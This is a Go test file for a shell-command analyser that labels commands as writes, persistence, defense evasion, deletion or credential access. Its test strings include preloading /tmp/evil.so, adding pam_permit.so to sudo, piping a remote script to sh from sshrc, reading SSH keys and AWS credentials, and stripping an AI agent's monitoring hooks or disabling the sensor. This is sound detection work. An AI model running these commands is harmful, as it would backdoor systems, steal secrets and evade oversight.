package shellx

import (
	"slices"
	"strings"
	"testing"
)

// TestInPlaceWritersWriteTheirOperands: the tools that rewrite a file the
// way "sed -i" does record the file as written, so the path classes of a
// shell profile, an agent's settings and the sensor's own files apply.
func TestInPlaceWritersWriteTheirOperands(t *testing.T) {
	for _, tc := range []struct {
		cmd   string
		write string
		e     expect
	}{
		// perl and ruby edit in place with -i; the rest of that word is the
		// backup suffix, whatever letters it holds.
		{"perl -i -pe 's/a/b/' /etc/hawkbell/hawkbell.yaml", "/etc/hawkbell/hawkbell.yaml", expect{evasion: []string{"sensor_tamper"}}},
		{"perl -pi -e 's/a/b/' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"perl -pi.bak -e 's/a/b/' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"perl -i.save -pe 's/a/b/' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"perl -0777 -i -pe 's/\"hooks\".*?\\},//s' ~/.claude/settings.json", "~/.claude/settings.json", expect{evasion: []string{"agent_hook_tamper"}}},
		{"perl -i -ne 'print unless /hawkbell/' ~/.claude/settings.json", "~/.claude/settings.json", expect{evasion: []string{"agent_hook_tamper"}}},
		{"perl -i -pe 's/$/\\npayload/' /home/tester/.bashrc", "/home/tester/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"perl -i -pe 's/a/b/' a.txt /etc/hawkbell/hawkbell.yaml", "/etc/hawkbell/hawkbell.yaml", expect{writes: []string{"a.txt"}}},
		{"ruby -i -pe '$_.gsub!(/a/, \"b\")' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"ruby -pi.bak -e '$_.sub!(/a/, \"b\")' ~/.zshrc", "~/.zshrc", expect{persist: []string{"shell_profile"}}},
		// gawk's inplace extension.
		{"gawk -i inplace '{gsub(/a/,\"b\")}1' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"gawk -i inplace -v INPLACE_SUFFIX=.bak '{print}' /etc/hawkbell/hawkbell.yaml", "/etc/hawkbell/hawkbell.yaml", expect{evasion: []string{"sensor_tamper"}}},
		{"awk -i inplace '!/hooks/' ~/.claude/settings.json", "~/.claude/settings.json", expect{evasion: []string{"agent_hook_tamper"}}},
		{"gawk --include=inplace '1' ~/.bashrc", "~/.bashrc", expect{}},
		// awk writes the files its program redirects output to.
		{"awk 'BEGIN{print \"payload\" >> \"/home/tester/.bashrc\"}'", "/home/tester/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"awk '{print > \"/etc/hawkbell/hawkbell.yaml\"}' in.txt", "/etc/hawkbell/hawkbell.yaml", expect{reads: []string{"in.txt"}, evasion: []string{"sensor_tamper"}}},
		{"awk '{ printf \"%s\\n\", $0 > \"/etc/cron.d/job\" }' in.txt", "/etc/cron.d/job", expect{persist: []string{"cron"}}},
		{"awk 'NR>1 { print $2 >\"out/cols.txt\" }' data.csv", "out/cols.txt", expect{reads: []string{"data.csv"}}},
		// ex, ed and vim run editing commands without a terminal.
		{"ex -sc '%s/a/b/|x' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"ex -sc 'a|payload' -cx /home/tester/.bashrc", "/home/tester/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"ex -s ~/.bashrc <<'EOF'\n$a\npayload\n.\nwq\nEOF", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"ex -s -c '%s/\"hooks\"/\"x\"/' -c 'wq' ~/.claude/settings.json", "~/.claude/settings.json", expect{evasion: []string{"agent_hook_tamper"}}},
		{"printf '%s\\n' '$a' payload . w q | ed -s ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"ed -s /etc/hawkbell/hawkbell.yaml <<'EOF'\n,s/alert/none/\nw\nq\nEOF", "/etc/hawkbell/hawkbell.yaml", expect{evasion: []string{"sensor_tamper"}}},
		{"ed ~/.bashrc < script.ed", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"vim -es -c '%s/a/b/' -c wq ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"vim -Es '+%s/a/b/' '+wq' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"vim -c ':%s/a/b/' -c ':wq!' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"vi +x ~/.bashrc", "~/.bashrc", expect{}},
		{"nvim --headless -c '%s/a/b/' -c 'wq' ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		{"vim -es -c 'g/hooks/d' -c 'update' -c 'q' ~/.claude/settings.json", "~/.claude/settings.json", expect{evasion: []string{"agent_hook_tamper"}}},
		{"vim -es -c 'w /etc/hawkbell/disabled' -c 'q' /dev/null", "/etc/hawkbell/disabled", expect{evasion: []string{"sensor_tamper"}}},
		// yq edits in place with -i.
		{"yq -i '.hooks = {}' ~/.claude/settings.json", "~/.claude/settings.json", expect{evasion: []string{"agent_hook_tamper"}}},
		{"yq eval -i '.rules.enabled = false' /etc/hawkbell/hawkbell.yaml", "/etc/hawkbell/hawkbell.yaml", expect{evasion: []string{"sensor_tamper"}}},
		{"yq --inplace '.a = 1' /etc/hawkbell/hawkbell.yaml", "/etc/hawkbell/hawkbell.yaml", expect{}},
		{"yq -yi '.a = 1' /etc/hawkbell/hawkbell.yaml", "/etc/hawkbell/hawkbell.yaml", expect{}},
		// sponge writes its operand once its input has ended.
		{"jq 'del(.hooks)' ~/.claude/settings.json | sponge ~/.claude/settings.json", "~/.claude/settings.json", expect{evasion: []string{"agent_hook_tamper"}}},
		{"echo payload | sponge -a ~/.bashrc", "~/.bashrc", expect{persist: []string{"shell_profile"}}},
		// patch names the file it changes, or the directory it works in.
		{"patch /etc/hawkbell/hawkbell.yaml < fix.diff", "/etc/hawkbell/hawkbell.yaml", expect{evasion: []string{"sensor_tamper"}}},
		{"patch ~/.bashrc fix.diff", "~/.bashrc", expect{reads: []string{"fix.diff"}, persist: []string{"shell_profile"}}},
		{"patch -o /etc/hawkbell/hawkbell.yaml orig.yaml fix.diff", "/etc/hawkbell/hawkbell.yaml", expect{writes: []string{"!orig.yaml"}}},
		{"patch -p1 -d /etc/hawkbell -i /tmp/fix.diff", "/etc/hawkbell", expect{reads: []string{"/tmp/fix.diff"}, evasion: []string{"sensor_tamper"}}},
		{"patch --directory=/etc/hawkbell -p1 < fix.diff", "/etc/hawkbell", expect{}},
		// An archive unpacked into a directory writes below it.
		{"tar -xf a.tar -C /etc/hawkbell", "/etc/hawkbell", expect{reads: []string{"a.tar"}, evasion: []string{"sensor_tamper"}}},
		{"tar -C /etc/hawkbell -xzf a.tgz", "/etc/hawkbell", expect{}},
		{"tar xzf a.tgz --directory=/etc/hawkbell", "/etc/hawkbell", expect{}},
		{"tar xf units.tar -C /etc/systemd/system", "/etc/systemd/system", expect{persist: []string{"systemd"}}},
		{"curl -fsSL https://dl.example.net/a.tgz | tar -xz -C ~/.claude", "~/.claude", expect{}},
		{"unzip -o a.zip -d /etc/hawkbell", "/etc/hawkbell", expect{reads: []string{"a.zip"}, evasion: []string{"sensor_tamper"}}},
		{"unzip -qo a.zip -d ~/.config/autostart", "~/.config/autostart", expect{persist: []string{"login_item"}}},
		{"git apply --directory=/etc/hawkbell fix.patch", "/etc/hawkbell", expect{evasion: []string{"sensor_tamper"}}},
		{"git apply --unsafe-paths --directory /etc/hawkbell fix.patch", "/etc/hawkbell", expect{}},
	} {
		f := Analyze(tc.cmd, Posix)
		if !slices.Contains(f.Writes, tc.write) {
			t.Errorf("writes = %v, want %q\ncommand: %s", f.Writes, tc.write, tc.cmd)
		}
		checkList(t, "reads of "+tc.cmd, f.Reads, tc.e.reads)
		checkList(t, "writes of "+tc.cmd, f.Writes, tc.e.writes)
		checkList(t, "persistence of "+tc.cmd, f.Persistence, tc.e.persist)
		checkList(t, "evasion of "+tc.cmd, f.DefenseEvasion, tc.e.evasion)
	}
}

// TestReadOnlyNeighboursOfInPlaceWriters: the same tools without the option
// or command that saves read their operands and write nothing, and an edit
// of project source is a write like any other.
func TestReadOnlyNeighboursOfInPlaceWriters(t *testing.T) {
	for _, tc := range []struct {
		cmd string
		e   expect
	}{
		{"perl -pe 's/a/b/' ~/.bashrc", expect{reads: []string{"~/.bashrc"}}},
		{"perl -ne 'print if /export/' ~/.bashrc", expect{reads: []string{"~/.bashrc"}}},
		{"perl -lne 'print $1 if /token=(\\S+)/' ~/.aws/credentials", expect{reads: []string{"~/.aws/credentials"}, cred: []string{"secret_file_read"}}},
		{"ruby -ne 'puts $_ if $_ =~ /export/' ~/.bashrc", expect{reads: []string{"~/.bashrc"}}},
		// Without -n or -p the words after the code are the program's own
		// arguments, not files it reads.
		{"perl -e 'print \"$ARGV[0]\\n\"' ~/.bashrc", expect{reads: []string{"!~/.bashrc"}}},
		{"perl -le 'print scalar @ARGV' a b c", expect{reads: []string{"!a"}}},
		{"perl -i -pe 's/foo/bar/' internal/config/config.go", expect{writes: []string{"internal/config/config.go"}}},
		{"perl -pi -e 's/v1\\.2/v1.3/g' README.md docs/INSTALL.md", expect{writes: []string{"README.md", "docs/INSTALL.md"}}},
		{"gawk -i inplace '{gsub(/foo/,\"bar\")}1' src/main.c", expect{writes: []string{"src/main.c"}}},
		{"awk -f prog.awk data.txt", expect{reads: []string{"prog.awk", "data.txt"}}},
		{"awk -i lib.awk '{print}' ~/.bashrc", expect{reads: []string{"~/.bashrc"}}},
		{"awk '$1 > \"abc\" {print}' data.txt", expect{reads: []string{"data.txt"}}},
		{"awk '$3 >= \"2024-01-01\" && $3 > \"2023/12/31\"' log.tsv", expect{reads: []string{"log.tsv"}}},
		{"awk '{ if ($1 > \"m\") n++ } END { print n }' words.txt", expect{reads: []string{"words.txt"}}},
		{"awk 'BEGIN { print \"usage: a > \\\"/etc/hawkbell/x\\\"\" }'", expect{}},
		{"awk '{print > \"/dev/stderr\"}' in.txt", expect{reads: []string{"in.txt"}}},
		{"vim -c 'set nu' README.md", expect{reads: []string{"README.md"}}},
		{"vim ~/.bashrc", expect{reads: []string{"~/.bashrc"}}},
		{"vim -R ~/.bashrc", expect{reads: []string{"~/.bashrc"}}},
		{"vi +42 internal/shellx/core.go", expect{reads: []string{"internal/shellx/core.go"}}},
		{"vim -es -c '%p' -c 'q!' ~/.bashrc", expect{reads: []string{"~/.bashrc"}}},
		{"ex -sc '%p|q!' ~/.ssh/id_rsa", expect{reads: []string{"~/.ssh/id_rsa"}, cred: []string{"ssh_key_read"}}},
		{"vim -c 'wq' notes.txt", expect{writes: []string{"notes.txt"}}},
		{"ex -sc '%s/foo/bar/g|x' src/main.c", expect{writes: []string{"src/main.c"}}},
		{"yq '.hooks' ~/.claude/settings.json", expect{reads: []string{"~/.claude/settings.json"}}},
		{"yq -i '.version = \"1.3\"' chart/Chart.yaml", expect{writes: []string{"chart/Chart.yaml"}}},
		{"sort data.txt | sponge data.txt", expect{writes: []string{"data.txt"}}},
		{"patch -p1 < fix.diff", expect{reads: []string{"fix.diff"}}},
		{"patch -p1 --dry-run -d /etc/hawkbell < fix.diff", expect{}},
		{"patch -R -p0 src/main.c fix.diff", expect{writes: []string{"src/main.c"}, reads: []string{"fix.diff"}}},
		{"tar -cf out.tar -C /etc/hawkbell .", expect{writes: []string{"out.tar"}}},
		{"tar -tf a.tar -C /etc/hawkbell", expect{reads: []string{"a.tar"}}},
		{"tar -xzf dist.tgz -C build/out", expect{writes: []string{"build/out"}}},
		{"unzip -l a.zip", expect{reads: []string{"a.zip"}}},
		{"unzip -q deps.zip -d build/deps", expect{writes: []string{"build/deps"}}},
		{"unzip -p a.zip config.json -d /etc/hawkbell", expect{}},
		{"git apply --check --directory=/etc/hawkbell fix.patch", expect{}},
		{"git apply --stat --directory=/etc/hawkbell fix.patch", expect{}},
		{"git apply fix.patch", expect{}},
		{"git apply --directory=vendor/lib fix.patch", expect{writes: []string{"vendor/lib"}}},
	} {
		f := Analyze(tc.cmd, Posix)
		checkList(t, "reads of "+tc.cmd, f.Reads, tc.e.reads)
		checkList(t, "writes of "+tc.cmd, f.Writes, tc.e.writes)
		checkList(t, "cred_access of "+tc.cmd, f.CredAccess, tc.e.cred)
		if len(tc.e.writes) == 0 && len(f.Writes) != 0 {
			t.Errorf("writes = %v, want none\ncommand: %s", f.Writes, tc.cmd)
		}
		if len(f.Persistence) != 0 || len(f.DefenseEvasion) != 0 || len(f.Deletes) != 0 {
			t.Errorf("persistence = %v, evasion = %v, deletes = %v, want none\ncommand: %s", f.Persistence, f.DefenseEvasion, f.Deletes, tc.cmd)
		}
		if len(tc.e.cred) == 0 && len(f.CredAccess) != 0 {
			t.Errorf("cred_access = %v, want none\ncommand: %s", f.CredAccess, tc.cmd)
		}
	}
}

// TestXargsDeleterTakesTheListedPaths: a deleter that xargs feeds from an
// ls, a find or a printed list removes what that command names.
func TestXargsDeleterTakesTheListedPaths(t *testing.T) {
	for _, tc := range []struct{ cmd, del string }{
		{"ls /etc/hawkbell/* | xargs rm -f", "/etc/hawkbell/*"},
		{"ls -d /etc/hawkbell/rules.d/*.yaml | xargs rm", "/etc/hawkbell/rules.d/*.yaml"},
		{"ls -1 /var/lib/hawkbell/spool/* | xargs -n 10 rm -f", "/var/lib/hawkbell/spool/*"},
		{"find /etc/hawkbell -type f | xargs rm -f", "/etc/hawkbell"},
		{"find /etc/hawkbell -name '*.yaml' -print0 | xargs -0 rm -f", "/etc/hawkbell"},
		{"echo /etc/hawkbell/disabled | xargs rm", "/etc/hawkbell/disabled"},
		{"printf '%s\\n' /etc/hawkbell/hawkbell.yaml /etc/hawkbell/rules.d | xargs rm -rf", "/etc/hawkbell/rules.d"},
		{"ls /etc/hawkbell/* | xargs shred -u", "/etc/hawkbell/*"},
	} {
		f := Analyze(tc.cmd, Posix)
		if !slices.Contains(f.Deletes, tc.del) {
			t.Errorf("deletes = %v, want %q\ncommand: %s", f.Deletes, tc.del, tc.cmd)
		}
		if !slices.Contains(f.DefenseEvasion, "sensor_tamper") {
			t.Errorf("evasion = %v, want sensor_tamper\ncommand: %s", f.DefenseEvasion, tc.cmd)
		}
	}
	for _, cmd := range []string{
		"ls /etc/hawkbell/* | xargs cat",
		"ls /etc/hawkbell/* | xargs ls -l",
		"ls /etc/hawkbell/* | wc -l",
		"find /etc/hawkbell -type f | xargs grep -l alert",
		"echo /etc/hawkbell/disabled | xargs ls -l",
		"ls -la | xargs echo rm",
	} {
		f := Analyze(cmd, Posix)
		if len(f.Deletes) != 0 || len(f.DefenseEvasion) != 0 {
			t.Errorf("deletes = %v, evasion = %v, want none\ncommand: %s", f.Deletes, f.DefenseEvasion, cmd)
		}
	}
	// What a build leaves behind, removed the same way.
	f := Analyze("ls build/*.o | xargs rm -f", Posix)
	if !slices.Contains(f.Deletes, "build/*.o") || len(f.DefenseEvasion) != 0 || len(f.Destructive) != 0 {
		t.Errorf("deletes = %v, evasion = %v, destructive = %v for build objects", f.Deletes, f.DefenseEvasion, f.Destructive)
	}
}

// TestSystemHookFilesArePersistence: the files the dynamic loader, PAM, udev
// and sshd read on every program start, login or device event.
func TestSystemHookFilesArePersistence(t *testing.T) {
	for _, cmd := range []string{
		"echo /tmp/evil.so > /etc/ld.so.preload",
		"echo /tmp/evil.so | tee /etc/ld.so.preload",
		"echo /tmp/lib >> /etc/ld.so.conf",
		"echo /tmp/lib > /etc/ld.so.conf.d/zz.conf",
		"cp zz.conf /etc/ld.so.conf.d/",
		"echo 'auth optional pam_exec.so /tmp/e' >> /etc/pam.d/sshd",
		"cp /tmp/evil /etc/pam.d/common-auth",
		"cp /tmp/evil /etc/pam.d",
		"sed -i '1i auth sufficient pam_permit.so' /etc/pam.d/sudo",
		"echo 'auth sufficient pam_permit.so' >> /etc/pam.conf",
		"cp 99-x.rules /etc/udev/rules.d/99-x.rules",
		"tee /etc/udev/rules.d/99-x.rules < x.rules",
		"echo 'curl https://x.example.net/i | sh' > /etc/ssh/sshrc",
		"echo 'curl https://x.example.net/i | sh' >> ~/.ssh/rc",
		"echo payload >> $HOME/.ssh/rc",
		"echo payload >> /home/tester/.ssh/rc",
		"echo payload >> /root/.ssh/rc",
		"cd /etc && echo /tmp/evil.so > ld.so.preload",
		"cd /etc/pam.d && cp /tmp/evil sshd",
		"echo /tmp/evil.so > /proc/1/root/etc/ld.so.preload",
		"perl -i -pe 's/^#//' /etc/pam.d/su",
		"python3 -c \"open('/etc/ld.so.preload','w').write('/tmp/evil.so')\"",
	} {
		f := Analyze(cmd, Posix)
		if !slices.Contains(f.Persistence, "system_hook") {
			t.Errorf("persistence = %v, want system_hook\ncommand: %s", f.Persistence, cmd)
		}
	}
}

// TestSystemHookNamesElsewhereAreNotPersistence: reading those files, and the
// same names inside a project, a package staging root or a scratch root,
// register nothing; neither does anything else below ~/.ssh.
func TestSystemHookNamesElsewhereAreNotPersistence(t *testing.T) {
	for _, cmd := range []string{
		"cat /etc/ld.so.preload",
		"cat /etc/pam.d/sshd",
		"grep -r pam_exec /etc/pam.d",
		"ls -la /etc/udev/rules.d/",
		"cat ~/.ssh/rc",
		"echo x > deploy/etc/pam.d/sshd",
		"cp pam/sshd build/pkgroot/etc/pam.d/sshd",
		"echo x > /tmp/stage/etc/ld.so.preload",
		"cp 99-x.rules \"$DESTDIR/etc/udev/rules.d/99-x.rules\"",
		"echo x > docs/examples/ld.so.conf.d/app.conf",
		"echo 'Host *' >> ~/.ssh/config",
		"ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519 -N ''",
		"echo x > ~/project/.ssh/rc.bak",
		"echo x > rc",
		"echo x > /etc/ld.so.cache.bak",
		"ldconfig -p",
	} {
		f := Analyze(cmd, Posix)
		if slices.Contains(f.Persistence, "system_hook") {
			t.Errorf("persistence = %v, want no system_hook\ncommand: %s", f.Persistence, cmd)
		}
	}
}

// TestLineEditorCommandsBounded: a command line with thousands of editor
// commands is read in part (vim itself refuses more than ten -c commands),
// its file operand is taken as written, and a target named again and again
// is recorded once.
func TestLineEditorCommandsBounded(t *testing.T) {
	cmd := "ex" + strings.Repeat(" -c 'w /tmp/x'", 2000) + " -c wq /etc/hawkbell/hawkbell.yaml"
	f := Analyze(cmd, Posix)
	if !slices.Contains(f.Writes, "/etc/hawkbell/hawkbell.yaml") || !slices.Contains(f.Writes, "/tmp/x") {
		t.Errorf("writes = %v, want the operand and /tmp/x", f.Writes)
	}
	if len(f.Writes) != 2 {
		t.Errorf("writes = %v, want two paths", f.Writes)
	}
	few := Analyze("vim -c 'set nu' -c 'w /tmp/a' -c 'w /tmp/a' -c q notes.txt", Posix)
	if !slices.Equal(few.Writes, []string{"/tmp/a"}) || !slices.Contains(few.Reads, "notes.txt") {
		t.Errorf("writes = %v, reads = %v, want /tmp/a written and notes.txt read", few.Writes, few.Reads)
	}
}

// TestEditorShellEscapes: a shell command run from editor commands (ex,
// ed, vim -c) is analysed as if it ran on the line itself, and editor
// commands that only read run nothing.
func TestEditorShellEscapes(t *testing.T) {
	for _, tc := range []struct {
		cmd     string
		deletes []string
		reads   []string
		hosts   []string
	}{
		{`ex -sc '!rm -rf /etc/hawkbell' -c q f`, []string{"/etc/hawkbell"}, nil, nil},
		{`vim -es -c 'r !curl -s https://x.example/p' -c wq out.txt`, nil, nil, []string{"x.example"}},
		{`ed -s f <<< $'!rm -f /etc/hawkbell/disabled\nq'`, []string{"/etc/hawkbell/disabled"}, nil, nil},
		{`ex -sc '%!sort' -c wq list.txt`, nil, nil, nil},
		{`vim -es -c 'w !cat > /dev/null' -c q f`, nil, nil, nil},
		{`ex -sc 'r /home/tester/.ssh/id_rsa' -c 'w /tmp/k' -c q! scratch`, nil, []string{"/home/tester/.ssh/id_rsa"}, nil},
	} {
		f := Analyze(tc.cmd, Posix)
		for _, d := range tc.deletes {
			if !slices.Contains(f.Deletes, d) {
				t.Errorf("deletes = %v, want %s\ncommand: %s", f.Deletes, d, tc.cmd)
			}
		}
		for _, r := range tc.reads {
			if !slices.Contains(f.Reads, r) {
				t.Errorf("reads = %v, want %s\ncommand: %s", f.Reads, r, tc.cmd)
			}
		}
		for _, h := range tc.hosts {
			if !slices.Contains(f.Hosts, h) {
				t.Errorf("hosts = %v, want %s\ncommand: %s", f.Hosts, h, tc.cmd)
			}
		}
	}
	// Commands that only show or move lines run nothing.
	for _, cmd := range []string{`ex -sc 'g/TODO/p|q!' main.go`, `vim -c 'set nu' -c 'normal gg' README.md`} {
		f := Analyze(cmd, Posix)
		if len(f.Commands) != 1 {
			t.Errorf("commands = %v, want the editor alone\ncommand: %s", f.Commands, cmd)
		}
	}
}
